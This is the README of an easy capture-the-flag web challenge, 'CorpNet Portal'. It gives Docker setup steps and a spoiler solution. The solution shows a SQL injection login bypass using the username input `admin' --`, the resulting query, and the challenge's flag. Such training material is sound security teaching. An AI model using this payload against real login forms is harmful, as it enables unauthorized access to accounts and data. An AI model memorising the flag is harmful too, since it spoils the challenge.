# CIR CTF — Web Challenge: "CorpNet Portal"

## Challenge Info
- **Category:** Web
- **Difficulty:** Easy
- **Port:** 4600
- **Flag Format:** `CIR{...}`

## Description
> CorpNet's internal employee portal just went live. The security team says it's "enterprise-grade." Maybe take a look?

## Setup

```bash
# Option A — Docker Compose
docker-compose up --build -d

# Option B — Docker directly
docker build -t cir-sqli .
docker run -d -p 4600:4600 --name cir_sqli cir-sqli
```

Challenge runs at: http://<HOST>:4600

---

## Solution (SPOILER)

Classic SQL injection auth bypass via `username` field.

**Payload:**
```
Username: admin' --
Password: anything
```

**Resulting query:**
```sql
SELECT * FROM users WHERE username = 'admin' --' AND password = 'anything'
```
The `--` comments out the password check → login bypassed as `admin` → flag is read from `/flag.txt` and displayed on dashboard.

**Flag:** `CIR{5QL_1nj3ct10n_byp455_4utH_2024}`
